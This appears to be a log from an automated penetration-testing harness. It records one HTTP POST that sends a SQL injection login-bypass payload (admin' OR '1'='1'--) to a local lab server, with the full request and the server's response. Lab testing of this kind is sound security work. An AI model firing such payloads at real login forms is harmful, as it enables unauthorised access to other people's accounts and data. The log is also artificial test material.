# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: sqli_true_payload_test
- **Call ID**: 3EbgKlL0aHTtzlKthp1OEyMOFHb

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin' OR '1'='1'-- &password=anything123&submit=submit
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32856/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32856/index.php)
[info] request packet (324 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32856
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 75

username=admin%27+OR+%271%27%3D%271%27--&password=anything123&submit=submit
[info] remote 127.0.0.1:32856 is open
[info] dns: 112ns, connect: 185.617µs, server: 3.085544ms, total: 3.84826ms
[info] response: HTTP/1.1 200 OK (body size: 23)
[info] response packet [size:339] saved to /home/djx/yakit-projects/temp/http-response-2775143362.txt
[info] response packet (339 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 02:10:21 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=tgsiuigit4uu9cc7t2qr61a61a; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html; charset=utf-8
Content-Length: 23

{"response":"username"}
``````````

## STDERR

(empty)
